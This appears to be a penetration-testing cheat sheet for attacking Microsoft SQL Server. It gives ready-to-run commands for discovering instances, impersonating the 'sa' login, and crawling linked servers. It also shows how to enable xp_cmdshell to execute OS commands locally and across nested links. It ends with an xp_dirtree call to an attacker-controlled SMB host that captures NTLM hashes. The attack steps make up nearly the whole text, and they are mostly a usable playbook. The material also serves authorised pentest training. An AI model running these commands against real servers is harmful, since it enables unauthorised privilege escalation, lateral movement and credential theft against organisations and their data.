# MSSQL Database Links & Impersonation

Microsoft SQL Server instances frequently run under privileged service accounts and maintain **linked servers** that bridge across domain and forest trust boundaries.

---

## 1. Discovery & Auth

{% tabs %}
{% tab title="Windows (PowerUpSQL)" %}
```powershell
. C:\AD\Tools\PowerUpSQL.ps1
Get-SQLInstanceDomain
Get-SQLConnectionTest -Instance <SQL_INSTANCE>
```
{% endtab %}
{% tab title="Linux (Impacket / NetExec)" %}
```bash
nxc mssql <TARGET_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN>
impacket-mssqlclient <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET> -windows-auth
```
{% endtab %}
{% endtabs %}

---

## 2. Check Login, Roles & Impersonation

```sql
SELECT SUSER_SNAME();
SELECT IS_SRVROLEMEMBER('sysadmin');

-- Find logins you can impersonate
SELECT distinct b.name FROM sys.server_permissions a
INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
WHERE a.permission_name = 'IMPERSONATE';

EXECUTE AS LOGIN = 'sa';
```

---

## 3. Enumerate & Crawl Linked Servers

{% tabs %}
{% tab title="Windows (PowerUpSQL)" %}
```powershell
Get-SQLServerLink -Instance <SQL_INSTANCE>
Get-SQLServerLinkCrawl -Instance <SQL_INSTANCE>
```
{% endtab %}
{% tab title="SQL (Native Queries)" %}
```sql
EXEC sp_linkedservers;
SELECT * FROM sys.servers;

-- Test identity on remote linked server
SELECT * FROM OPENQUERY("[LINKED_SERVER]", 'SELECT SUSER_SNAME(); SELECT IS_SRVROLEMEMBER(''sysadmin'');');
```
{% endtab %}
{% endtabs %}

---

## 4. Command Execution (`xp_cmdshell`) & Multi-Hop Links

```powershell
# PowerUpSQL helper
Invoke-SQLOSCmd -Instance <SQL_INSTANCE> -Command "whoami" -RawResults
```
```sql
-- Local SQL instance
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';

-- Across a single linked server
EXEC ('sp_configure ''show advanced options'', 1; RECONFIGURE;') AT [LINKED_SERVER];
EXEC ('sp_configure ''xp_cmdshell'', 1; RECONFIGURE;') AT [LINKED_SERVER];
EXEC ('xp_cmdshell ''whoami'';') AT [LINKED_SERVER];

-- Multi-hop nested link execution
EXEC ('EXEC (''xp_cmdshell ''''whoami'''';'') AT [LINKED_SERVER_2]') AT [LINKED_SERVER_1];
```

### NTLM Capture via `xp_dirtree`
Force the SQL service account to authenticate to an SMB listener (Responder / `ntlmrelayx`):
```sql
EXEC master..xp_dirtree '\\<ATTACKER_IP>\share';
```

